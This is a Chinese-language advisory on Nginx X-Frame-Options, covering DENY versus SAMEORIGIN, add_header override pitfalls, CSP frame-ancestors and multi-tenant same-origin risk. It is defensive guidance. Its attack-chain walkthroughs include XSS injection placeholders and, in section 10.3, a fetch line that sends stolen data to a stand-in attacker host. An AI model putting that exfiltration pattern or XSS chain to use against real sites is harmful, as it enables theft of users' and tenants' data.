# Nginx X-Frame-Options 安全评估：全局 DENY 与 API 级 SAMEORIGIN 的权衡

> **核查结论（2026-12-06，已按 MDN / CSP 规范与 Nginx 官方行为复核）：总体正确，可以作为决策依据。**
> 核心结论都成立：`DENY` 最安全；`SAMEORIGIN` 依赖同源无 XSS；Nginx 的 `add_header` 在 location 里会整组覆盖父级；`ALLOW-FROM` 已废弃；多租户共用同一域名时 `SAMEORIGIN` 的风险会扩散到所有租户。
> 本次修订修正了 4 处不准确 / 易误导的表述（见下），并把 §5.1 的 CSP `frame-ancestors` 展开为完整说明：
> 1. **§4.2 原表述错误**：外部客户站不能用 `SAMEORIGIN`，只有同源才能用它；要允许外部站嵌入，唯一办法是 CSP `frame-ancestors`。
> 2. **§2.1 / §10.3 的表述不完整**：同源 XSS 本身已能直接 `fetch` API 偷数据，不必绕道 iframe。`SAMEORIGIN` 带来的增量风险主要是**同源不可信页面对你的页面做点击劫持 / 框内诱导操作**，以及在直接请求被其他机制挡住时仍可读框内内容。不能把 iframe 写成 XSS 偷数据的唯一路径。
> 3. **§10.6 原表述错误**：`DENY` 的页面即使同源 JS 也**不能**用 iframe 嵌入它。正确说法是：同源 XSS 虽然嵌不进 `DENY` 页面，但可以直接发请求调 API，所以 `DENY` 防的是“被框住骗点击”，不是“同源 JS 读数据”。
> 4. **§5.3 / §7.1 的 `ALLOW-FROM` 与 `X-XSS-Protection` 表述偏弱**：`ALLOW-FROM` 不是“支持差”，而是现代浏览器直接忽略整个头，页面等于**对所有人可框、fail-open**；`X-XSS-Protection` 则是已被 Chrome / 现代浏览器移除的旧头，不应再作为防线依赖，模板里保留仅作兼容，见 §7.1 注释。

## 1. 问题背景

作为 API 接入平台，你的当前配置策略是：

```nginx
# 主配置文件（全局默认）
add_header X-Frame-Options "DENY" always;
```

```nginx
# 特定 API 的 location 配置
add_header X-Frame-Options "SAMEORIGIN" always;
```

你希望评估这个做法是否存在安全隐患。

---

## 2. X-Frame-Options 三种值的含义与风险

| 值 | 含义 | 风险等级 |
|----|------|----------|
| `DENY` | 完全禁止任何来源的 iframe 嵌入 | 低（最安全） |
| `SAMEORIGIN` | 仅允许同源页面嵌入 iframe | 中（有一定风险） |
| `ALLOW-FROM uri` | 仅允许指定 URI 嵌入（浏览器支持差，已废弃） | 高（不推荐） |

### 2.1 SAMEORIGIN 的风险分析

**SAMEORIGIN 允许同源 iframe 嵌入意味着什么？**

如果攻击者能在你的同源域名下注入恶意 JavaScript（例如通过 XSS 漏洞），攻击流程如下：

```
1. 攻击者在 www.abc.com/search?q=<script>恶意代码</script> 注入 XSS
2. 用户访问该页面，恶意 JS 在用户浏览器执行
3. 恶意 JS 创建隐藏 iframe 嵌入需要 SAMEORIGIN 的 API 页面
4. 由于同源，恶意 JS 可以读取 iframe 内容（DOM、localStorage 等）
5. 敏感数据（API 响应、token 等）被盗走
```

**关键结论**：SAMEORIGIN 的安全性**依赖于同源没有任何 XSS 漏洞**。

> **补充说明（避免误读）**：上面第 3–4 步是成立的，但不是 XSS 偷数据的唯一路径——同源 XSS 本身就已经和你的 API 同源，它即使不建 iframe，也可以直接 `fetch('/api/...')`（带上用户 Cookie）调 API、读响应。所以 `SAMEORIGIN` 真正新增的风险不是“让 XSS 能偷数据”（XSS 本来就能），而是：**任何同源页面——包括你不信任的租户页面、用户可控内容页——都可以把你的页面框起来做点击劫持**：把你的页面盖一层透明层，诱导用户在不知情的情况下点“确认 / 转账 / 授权”按钮；或者在直接请求被 CORS / 其他机制限制时，仍通过同源 iframe 读框内渲染出来的内容。换句话说，`SAMEORIGIN` 把“谁能框你”的信任范围扩大到了**整个同源的所有页面**，而不只是你自己的页面。

---

## 3. Nginx add_header 覆盖机制的核心问题

### 3.1 覆盖而非继承

这是最容易被忽视的安全隐患。如果你在 API location 中定义：

```nginx
location /api/v1/embeddable {
    add_header X-Frame-Options "SAMEORIGIN" always;
    # ... 其他配置
}
```

**这个 add_header 会覆盖父级（server/http）的所有 add_header，不仅仅是 X-Frame-Options！**

这意味着以下安全头也会丢失：

| 丢失的安全头 | 安全影响 |
|-------------|---------|
| `X-Content-Type-Options: nosniff` | 浏览器可能 MIME sniff，导致 XSS 风险增加 |
| `Strict-Transport-Security` | 无法强制 HTTPS，增加中间人攻击风险 |
| `X-Frame-Options: DENY` | 点击劫持保护被降级为 SAMEORIGIN |

### 3.2 正确做法：重新包含所有安全头

如果必须在 API 级别覆盖 X-Frame-Options 为 SAMEORIGIN，必须**同时重新包含所有其他安全头**：

```nginx
# 安全头配置片段 /etc/nginx/snippets/security-headers-deny.conf
add_header X-Content-Type-Options nosniff always;
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;
add_header X-Frame-Options DENY always;

# 安全头配置片段 /etc/nginx/snippets/security-headers-sameorigin.conf
add_header X-Content-Type-Options nosniff always;
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;
add_header X-Frame-Options SAMEORIGIN always;
```

```nginx
# API 需要 SAMEORIGIN
location /api/v1/embeddable {
    include /etc/nginx/snippets/security-headers-sameorigin.conf;
    # 其他 API 特定配置
}
```

---

## 4. 安全评估矩阵

### 4.1 你的当前方案风险

| 风险点 | 严重程度 | 描述 |
|--------|----------|------|
| SAMEORIGIN 暴露同源 XSS 风险 | **高** | 如果同源存在任何 XSS，iframe 内容可被恶意 JS 读取 |
| 覆盖导致其他安全头丢失 | **高** | 如果不重新包含，X-Content-Type-Options 等关键头丢失 |
| 点击劫持攻击面扩大 | **中** | 攻击者可构造恶意页面嵌入你的 API 进行操作 |

### 4.2 场景分析

| 场景 | 推荐配置 | 原因 |
|------|----------|------|
| 内部 API，无 iframe 需求 | `DENY` | 最安全，无攻击面 |
| 需要让客户网站嵌入 iframe | **CSP `frame-ancestors`（唯一办法）** | 客户网站是外部源，`SAMEORIGIN` 根本放行不了它；只有 `frame-ancestors` 能点名外部源，见 §5.1 |
| 需要让特定外部站点嵌入 | **不推荐 X-Frame-Options** | 使用 CSP `frame-ancestors` 替代 |
| 纯后端 API（无页面渲染） | `DENY` | 无需考虑 iframe 场景 |

---

## 5. 推荐方案

### 5.1 方案 A：使用 CSP frame-ancestors 替代 X-Frame-Options（推荐）

#### 5.1.1 它到底解决什么问题：点击劫持（Clickjacking / UI Redressing）

`frame-ancestors` 解决的不是 XSS、不是 CSRF、不是“别人直接调你的 API”，而是**一个很具体的问题：别人把你的页面框进他自己的页面里，骗用户去点**。

典型攻击是这样的：

```
1. 攻击者做一个看似正常的页面（抽奖、验证码、视频播放）
2. 在这个页面里放一个透明 / 1px / 被遮住的 <iframe src="https://www.abc.com/...">
   —— 框里是你真实的页面，比如“确认转账 / 授权 / 删除”按钮
3. 攻击者在 iframe 上面盖一层诱饵按钮（“点我领奖”）
4. 用户以为在点领奖，实际点的是你页面里的确认按钮
   —— 浏览器认为这是用户本人在你的站上点的，Cookie / 登录态都带上了
```

`X-Frame-Options: DENY` 能防这个，`SAMEORIGIN` 只能防**跨站**框你、防不住**同站**框你，而 `frame-ancestors` 的价值是：**在防住点击劫持的同时，还能精确点名“谁可以框我”**——这是 `X-Frame-Options` 天生做不到的：

| 需求 | `X-Frame-Options` | CSP `frame-ancestors` |
|------|-------------------|------------------------|
| 谁都不能框 | `DENY` ✅ | `'none'` ✅ |
| 只有自己能框 | `SAMEORIGIN` ✅ | `'self'` ✅ |
| 只有 A 客户能框 | ❌ 做不到（`ALLOW-FROM` 已废弃，浏览器会忽略） | `https://trusted-customer.com` ✅ |
| 自己 + A + B 都能框 | ❌ 做不到 | `'self' https://a.com https://b.com` ✅ |
| 自己 + 所有子域能框 | ❌ 做不到 | `'self' https://*.abc.com` ✅ |
| 检查整条嵌套链（A 框 B，B 再框你） | 只看直接父页面 | ✅ 检查**每一个**祖先页面，任一祖先不在白名单就拦截 |

所以一句话：**`frame-ancestors` 是 X-Frame-Options 的现代替代品，解决的是“既要防点击劫持，又要允许指定外部可信方嵌入”这个 XFO 表达不了的需求。** 如果你的需求只是“谁都别框”，`DENY` 就够了，不必上 CSP；只有当你要放行某个外部客户时，才必须用它。

#### 5.1.2 逐行精讲：`add_header Content-Security-Policy "frame-ancestors https://trusted-customer.com;" always;`

```nginx
add_header Content-Security-Policy "frame-ancestors https://trusted-customer.com;" always;
```

把它拆成 5 段，每段都不能换：

**① `add_header` —— Nginx 的“在响应里追加一个头”指令**

不是 `set_header`（那是改发给上游的请求头）。它是在 Nginx 把响应发给浏览器之前，往响应头里加一行。注意 §3.1 的覆盖陷阱同样适用于它：**只要这个 `location` 里写了任何一条 `add_header`，父级的全部 `add_header`（包括 HSTS、`X-Content-Type-Options` 等）都会被整组丢掉**，必须用 `include` 片段把整套头重新带进来。

**② `Content-Security-Policy` —— 头名：内容安全策略**

浏览器看到这个头名，就知道后面是 CSP 策略。CSP 本来是一大套指令（`script-src`、`default-src` 等），这里只用其中一条。注意两点：
- 它**只能用 HTTP 响应头下发**，写在 `<meta http-equiv="Content-Security-Policy">` 里对 `frame-ancestors` 是无效的，浏览器会忽略。
- 它只控制“这个响应能不能被框”，**不控制**这个页面里的 JS 能加载什么、不能发什么请求——别把它当成万能 CSP。

**③ `frame-ancestors https://trusted-customer.com` —— 指令本体：谁能当我的“祖先”**

- `frame-ancestors` = “允许哪些页面把我放进 `<iframe>` / `<frame>` / `<object>` 里”。浏览器在渲染前会检查**整条祖先链**：直接父页面、爷爷页面……任何一个不在名单里，就拒绝渲染（浏览器控制台会报 `Refused to display ... in a frame because an ancestor violates the following Content Security Policy directive: "frame-ancestors ..."`）。
- `https://trusted-customer.com` = 白名单里唯一允许的源。写法是**协议 + 域名**，含义很精确：
  - 只允许 `https`，`http://trusted-customer.com` 不算；
  - 只允许这个域名本身，`sub.trusted-customer.com`、`* .trusted-customer.com` 都不算（要放行子域须写 `https://*.trusted-customer.com`）；
  - 端口默认 443，其他端口不算（除非显式写 `:8443`）。
- **最容易踩的坑：这行没有写 `'self'`，所以连你自己都不能框自己。** `frame-ancestors https://trusted-customer.com` 的意思是“全世界只有 trusted-customer.com 能框我，我自己的站框我自己也会被拦”。如果你既要自己能嵌、又要客户能嵌，必须写成：
  ```nginx
  add_header Content-Security-Policy "frame-ancestors 'self' https://trusted-customer.com;" always;
  ```
  同理，`'none'` = 谁都不能框（等价 `DENY`），`'self'` = 只有同源能框（等价 `SAMEORIGIN`）。`'self'` 和 `'none'` 必须加单引号，域名不用。

**④ 末尾的 `;` —— 指令分隔符**

CSP 里每条指令以 `;` 结束。这里只有一条指令，所以这个 `;` 是这条指令的结束符。如果以后要加第二条指令（例如 `; default-src 'self'`），就写在它后面。只写 `frame-ancestors` 时，没有 `default-src` 兜底——这是对的，`frame-ancestors` 本来就没有 `default-src` 回退，漏写不会被别的指令替代。

**⑤ `always` —— 连错误响应也要带上这个头**

没有 `always` 时，Nginx 只在 200 / 201 / 204 / 206 / 301 / 302 / 303 / 304 / 307 / 308 这些成功响应上加头，404 / 500 / 502 等错误响应上**没有**这个头。有 `always` 才对所有状态码都加。点击劫持的攻击面恰恰包括错误页（错误页也可能带按钮 / 表单），所以安全头一律要加 `always`。

**这行最终的实际效果（用一句话说）：**

> 浏览器收到这个响应后，只允许 `https://trusted-customer.com` 的页面把我嵌进 iframe；其他任何网站（包括攻击者的站，也包括你自己的站）嵌我都会被浏览器直接拒绝渲染。

**它不解决什么（别指望它做这些）：**
- ❌ 不防 XSS：攻击者如果能在你的站里注 JS，他不需要框你，直接就能操作页面。
- ❌ 不防直接访问 / 直接调 API：用户直接打开这个 URL、或用 `curl` / `fetch` 调它，`frame-ancestors` 不管。
- ❌ 不防 CSRF：跨站请求伪造靠 `SameSite` Cookie / CSRF Token 防，不是靠它。
- ❌ 不隔离租户数据：它只管“能不能被框”，不管同源页面之间能不能互相读 `localStorage` / 调 API（那是同源策略和 §10 的子域隔离要管的事）。
- ❌ 不防“可信客户本身被攻破”：如果 `trusted-customer.com` 自己有 XSS，攻击者在它上面框你，浏览器会放行——所以白名单里的每个域都要同样可信。

#### 5.1.3 基础写法（按需选一行）

```nginx
# 谁都不能框（等价 DENY，最安全）
add_header Content-Security-Policy "frame-ancestors 'none';" always;
# 只有自己能框（等价 SAMEORIGIN）
add_header Content-Security-Policy "frame-ancestors 'self';" always;
# 只有自己 + 指定客户能框（最常用）
add_header Content-Security-Policy "frame-ancestors 'self' https://trusted-customer.com;" always;
# 只有指定客户能框，自己也不能框（就是上面逐行讲的那行）
add_header Content-Security-Policy "frame-ancestors https://trusted-customer.com;" always;
# 多个客户 / 子域
add_header Content-Security-Policy "frame-ancestors 'self' https://a.com https://*.b.com;" always;
```

#### 5.1.4 和 X-Frame-Options 一起用：谁说了算？

**现代浏览器：CSP 赢，XFO 被忽略。** 规范明确规定：响应里一旦有强制执行的（非 Report-Only 的）`frame-ancestors`，浏览器就**必须忽略** `X-Frame-Options`。所以下面这对组合不是“双重保险”，而是“现代浏览器听 CSP，老浏览器听 XFO”：

```nginx
# 推荐的配对写法：CSP 写真实白名单，XFO 写最严的、能兜底的值
add_header Content-Security-Policy "frame-ancestors 'self' https://trusted-customer.com;" always;
add_header X-Frame-Options "SAMEORIGIN" always;
```

- 现代浏览器：按 CSP 放行 `self + trusted-customer.com`，XFO 被忽略。
- 不支持 CSP `frame-ancestors` 的老浏览器（IE 等）：按 XFO `SAMEORIGIN`，只放行自己，客户嵌不进来——**fail-safe（宁可不好用，也不放错人）**，而不是 fail-open。
- ⚠️ 千万别配反了：如果你写 `X-Frame-Options: DENY` + `frame-ancestors https://trusted-customer.com`，现代浏览器会放行客户（CSP 赢），老浏览器会全拦住——行为不一致，排障时会很困惑。配对原则是：**XFO 选那个“在老浏览器上最接近 CSP 意图、且更严”的值**（要放外部客户时就是 `SAMEORIGIN`；谁都不放时就是 `DENY` + `'none'`）。

> 另外注意：`Content-Security-Policy-Report-Only` 里的 `frame-ancestors` **不**会覆盖 XFO，它只上报、不拦截，适合先上线观察、确认没有误拦合法嵌入后再切到强制模式。

#### 5.1.5 上线前验证

```bash
# 1. 看响应头是否真的发出去了（注意：location 里有 add_header 会丢父级头，见 §3.1）
curl -sk -D - -o /dev/null https://www.abc.com/api/v1/embeddable-customer

# 应看到类似：
# Content-Security-Policy: frame-ancestors 'self' https://trusted-customer.com;
# X-Frame-Options: SAMEORIGIN

# 2. 浏览器里验证：从 trusted-customer.com 的页面嵌它 → 应正常显示；
#    从任意其他站（或直接在控制台建一个 about:blank iframe）嵌它 → 应被拦，
#    控制台出现 "Refused to display ... frame-ancestors ..." 报错。
```

**优势**：
- `frame-ancestors 'none'` 等同于 `X-Frame-Options: DENY`
- `frame-ancestors 'self'` 等同于 `X-Frame-Options: SAMEORIGIN`
- 可以指定多个允许的源
- 更细粒度的控制

### 5.2 方案 B：仅对确需嵌入的 API 使用 SAMEORIGIN

如果确实需要支持 iframe 嵌入：

```nginx
# 默认全局 DENY
server {
    include /etc/nginx/snippets/security-headers-deny.conf;
}

# 需要嵌入的 API（单独 server 块或独立 location）
server {
    # 确需嵌入的 API 使用 SAMEORIGIN
    include /etc/nginx/snippets/security-headers-sameorigin.conf;
    
    location /api/v1/embeddable {
        # API 特定配置
    }
}
```

### 5.3 方案 C：使用 ALLOW-FROM（不推荐——应删除，不是“慎用”）

```nginx
# 仅当有明确的白名单 URL 时考虑
add_header X-Frame-Options "ALLOW-FROM https://trusted-customer.com" always;
```

**警告**：浏览器支持很差，Chrome 已完全不支持。**更准确的说法是：现代浏览器（Chrome / Firefox / Safari）看到 `ALLOW-FROM` 会把整个 `X-Frame-Options` 头当作无效值直接忽略，页面等于对所有人可框——是 fail-open，不是“保护弱一点”。** 要放行指定外部源只能用 §5.1 的 CSP `frame-ancestors`，这行配置应直接删掉，不要留着当摆设。

---

## 6. 安全检查清单

如果你决定使用 SAMEORIGIN，务必确保：

- [ ] **已重新包含所有安全头**（X-Content-Type-Options、HSTS 等）
- [ ] **同源无 XSS 漏洞**（定期进行代码扫描和安全测试）
- [ ] **评估 API 数据敏感性**（如果 API 返回敏感数据，不应允许 iframe）
- [ ] **考虑使用 CSP frame-ancestors** 替代 X-Frame-Options
- [ ] **记录允许 SAMEORIGIN 的 API 列表**，便于审计
- [ ] **客户/用户知情同意**（他们应该知道数据可能通过 iframe 被同源 JS 访问）

---

## 7. 配置文件模板

### 7.1 完整的 snippet 文件

```nginx
# /etc/nginx/snippets/security-headers-deny.conf
# 全局安全头（DENY）
add_header X-Content-Type-Options nosniff always;
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;
add_header X-Frame-Options DENY always;
add_header X-XSS-Protection "1; mode=block" always;
add_header Referrer-Policy "strict-origin-when-cross-origin" always;

# /etc/nginx/snippets/security-headers-sameorigin.conf
# API 嵌入场景安全头（SAMEORIGIN）
add_header X-Content-Type-Options nosniff always;
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;
add_header X-Frame-Options SAMEORIGIN always;
add_header X-XSS-Protection "1; mode=block" always;
add_header Referrer-Policy "strict-origin-when-cross-origin" always;

# /etc/nginx/snippets/security-headers-csp.conf
# CSP 方案（推荐）
# 注意：CSP 写真实白名单，XFO 写老浏览器兜底值（见 §5.1.4）；只放外部客户时 XFO 用 SAMEORIGIN，谁都不放时用 DENY
add_header Content-Security-Policy "frame-ancestors 'self' https://trusted-customer.com;" always;
add_header X-Frame-Options SAMEORIGIN always;
add_header X-Content-Type-Options nosniff always;
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;
add_header X-XSS-Protection "1; mode=block" always;  # 遗留头：现代浏览器已移除 XSS Auditor，留着无害但别依赖它防 XSS
```

> 注：上面三个片段里的 `X-XSS-Protection "1; mode=block"` 是历史遗留。Chrome 等现代浏览器已移除内置 XSS 过滤器，这个头现在基本不起作用，防 XSS 要靠输出编码 / CSP `script-src` / 输入校验，不要把它当成防线。保留它只是为了兼容极老浏览器，删掉也不影响安全等级。

### 7.2 使用示例

```nginx
# 主配置
server {
    listen 443 ssl;
    server_name www.abc.com;
    
    # 默认使用 DENY
    include /etc/nginx/snippets/security-headers-deny.conf;
    
    # 大部分 API 走默认
    location /api/v1/internal {
        proxy_pass http://backend;
    }
    
    # 需要嵌入的 API 使用 SAMEORIGIN
    location /api/v1/embeddable-customer {
        include /etc/nginx/snippets/security-headers-sameorigin.conf;
        proxy_pass http://backend;
    }
}
```

---

## 8. 测试验证

```bash
# 测试 DENY 配置的 API
curl -I https://www.abc.com/api/v1/internal

# 验证响应头
# X-Frame-Options: DENY
# X-Content-Type-Options: nosniff
# Strict-Transport-Security: max-age=...

# 测试 SAMEORIGIN 配置的 API
curl -I https://www.abc.com/api/v1/embeddable-customer

# 验证响应头
# X-Frame-Options: SAMEORIGIN
# X-Content-Type-Options: nosniff  # 确保没有丢失
# Strict-Transport-Security: max-age=...
```

---

## 9. 总结建议

| 建议 | 说明 |
|------|------|
| **优先使用 CSP frame-ancestors** | 更灵活，支持白名单 |
| **确需 SAMEORIGIN 时必须重新包含所有头** | 防止覆盖导致安全头丢失 |
| **评估 API 敏感数据** | 敏感数据不应通过 iframe 暴露 |
| **定期安全扫描同源 XSS** | SAMEORIGIN 安全性依赖无 XSS |
| **记录和审计** | 追踪哪些 API 使用了 SAMEORIGIN |

**最终建议**：如果 API 平台的大部分 API 不需要 iframe 嵌入功能，保持全局 `DENY` 是最安全的选择。仅为确有需要的少数 API 开启 `SAMEORIGIN`，并确保这些 API 返回的数据不包含高度敏感信息（如认证 token、个人隐私数据等）。

---

## 10. 多租户场景下的 SAMEORIGIN 安全评估（追加）

### 10.1 场景描述

你的架构是**同一域名下按 Location path 划分多个用户/租户**：

```
www.abc.com/tenant-a/api/...  → 用户 A 的 API
www.abc.com/tenant-b/api/...  → 用户 B 的 API
www.abc.com/tenant-c/api/...  → 用户 C 的 API
```

其中某些租户的 API 开启了 `SAMEORIGIN`（允许 iframe 嵌入），而其他租户可能是普通 API。

### 10.2 核心问题

**如果攻击者能在同域名任意路径注入 XSS，是否能攻击使用 SAMEORIGIN 的其他租户？**

**答案：是，攻击完全成立。**

### 10.3 攻击链分析

```
┌─────────────────────────────────────────────────────────────┐
│ 攻击场景：Tenant-A 的 API 开启了 SAMEORIGIN                   │
│           Tenant-B 被攻击者注入了 XSS                         │
└─────────────────────────────────────────────────────────────┘

攻击流程：

1. 攻击者通过 XSS 在 Tenant-B 的路径注入恶意 JS
   www.abc.com/tenant-b/user/profile?name=<script>恶意代码</script>

2. 受害者访问 Tenant-B 的页面，恶意 JS 在浏览器执行
   恶意 JS 与 www.abc.com 同源（因为是同一域名）

3. 恶意 JS 创建隐藏 iframe 嵌入 Tenant-A 的 SAMEORIGIN API
   <iframe src="www.abc.com/tenant-a/api/embeddable"></iframe>

4. 由于 iframe 页面与恶意 JS 同源，恶意 JS 可以：
   - 读取 iframe 的完整 DOM
   - 访问 iframe 的 localStorage/sessionStorage
   - 读取 iframe 内的 API 响应（包括敏感数据）

5. 恶意 JS 将窃取的敏感数据外带
   fetch('https://attacker.com/steal?data=' + stolenData)
```

### 10.4 同源策略的关键点

同源策略的"同源"定义是：**协议 + 域名 + 端口**，**与路径无关**。

```
www.abc.com/tenant-a/api    → origin = https://www.abc.com
www.abc.com/tenant-b/api    → origin = https://www.abc.com  （相同！）
www.abc.com/any/path        → origin = https://www.abc.com  （相同！）
```

因此：
- Tenant-B 的 XSS 与 Tenant-A 的 SAMEORIGIN API **是同源的**
- SAMEORIGIN 的保护在 XSS 面前**完全失效**

### 10.5 风险评估矩阵

| 风险因素 | 严重程度 | 说明 |
|---------|----------|------|
| 任意租户存在 XSS | **致命** | 可攻击所有使用 SAMEORIGIN 的租户 |
| 多租户共享域名 | **高** | 攻击面从单一路径扩大到所有租户路径 |
| SAMEORIGIN API 返回敏感数据 | **高** | 即使 XSS 在其他租户，也可窃取数据 |
| 攻击隐蔽性 | **高** | 恶意 JS 在受害者浏览器执行，难检测 |

### 10.6 更危险的攻击场景

如果攻击者控制了某个**使用 SAMEORIGIN 的租户**（例如 Tenant-A 本身被入侵）：

```
1. 攻击者直接在自己的租户页面植入恶意 JS
2. 恶意 JS 可以嵌入其他所有使用 SAMEORIGIN 的租户 API
3. 至于设置了 DENY 的 API：同源 JS 同样**嵌不进去**它（DENY 连同源都不放行，这点没变）。
   但 DENY 防不住的是另一条路——同源 JS 不需要 iframe，可以直接 `fetch` 调那个 API 读数据。
   所以 DENY 防的是“被框住骗点击”，不是“同源 JS 读数据”；后者要靠“别让攻击者拿到同源 JS 执行权”（防 XSS）和接口鉴权来防。
```

**关键结论**：当多租户共享同一域名时，SAMEORIGIN 的安全性**不仅依赖你自己的路径无 XSS，而是依赖所有租户的所有路径都无 XSS**。

### 10.7 多租户场景的安全建议

#### 10.7.1 如果必须使用 SAMEORIGIN

```nginx
# 为每个租户使用独立的子域名（隔离 origin）
tenant-a.api.abc.com
tenant-b.api.abc.com

# 这样 XSS 在 tenant-b.api.abc.com 无法嵌入 tenant-a.api.abc.com
# 因为是不同 origin
```

#### 10.7.2 考虑使用 CSP frame-ancestors 限制

```nginx
# 不允许任何 iframe 嵌入
add_header Content-Security-Policy "frame-ancestors 'none';" always;

# 或仅允许特定受控域名
add_header Content-Security-Policy "frame-ancestors https://trusted-portal.abc.com;" always;
```

#### 10.7.3 对敏感 API 使用 DENY

```nginx
# 即使是 embeddable API，如果返回敏感数据，仍使用 DENY
location /api/v1/sensitive-data {
    add_header X-Frame-Options DENY always;
    # 重新包含所有安全头
    add_header X-Content-Type-Options nosniff always;
    add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
}
```

#### 10.7.4 最小化 SAMEORIGIN API 的数量

```nginx
# 默认全局 DENY
server {
    include /etc/nginx/snippets/security-headers-deny.conf;
}

# 仅对极少数确需嵌入且数据不敏感的 API 使用 SAMEORIGIN
location /public/embeddable/dashboard {
    # 此 API 必须：
    # 1. 不返回敏感数据（无 auth token、无 PII）
    # 2. 所有租户路径都无 XSS 漏洞
    # 3. 用户明确知情同意嵌入风险
    include /etc/nginx/snippets/security-headers-sameorigin.conf;
}
```

### 10.8 多租户隔离的最佳实践

| 方案 | 隔离程度 | 成本 | 适用场景 |
|------|---------|------|---------|
| 独立子域名 | 完全隔离 | 中 | 多租户需要 SAMEORIGIN 时 |
| 统一 DENY | 最安全 | 低 | 大多数多租户 API 场景 |
| CSP frame-ancestors | 中等 | 中 | 需要细粒度控制嵌入来源 |
| 每租户独立证书/域名 | 完全隔离 | 高 | 高安全要求场景 |

### 10.9 审计清单（多租户场景）

- [ ] **识别所有使用 SAMEORIGIN 的 API 路径**
- [ ] **评估每个 SAMEORIGIN API 返回的数据敏感性**
- [ ] **检查所有租户路径的 XSS 防护措施**
- [ ] **考虑迁移到独立子域名隔离**
- [ ] **如果不能隔离，至少确保所有租户路径都有严格的输入验证**
- [ ] **定期进行全域名 XSS 扫描**
- [ ] **考虑使用 WAF 防护 XSS 攻击**

### 10.10 最终结论

**在多租户按路径划分且共享同一域名的情况下，使用 SAMEORIGIN 是一个高风险选择。**

核心原因：
1. **攻击面扩展**：任意租户的 XSS 都能攻击所有 SAMEORIGIN API
2. **木桶效应**：安全性取决于所有租户中最薄弱的那个
3. **数据泄露风险**：SAMEORIGIN API 返回的数据可能在不知情情况下被窃取

**推荐做法**：
- 尽量使用 `DENY`，避免 SAMEORIGIN
- 如需 SAMEORIGIN，优先考虑子域名隔离
- 定期审计所有租户路径的 XSS 漏洞
- 使用 CSP frame-ancestors 替代 X-Frame-Options 以获得更细粒度控制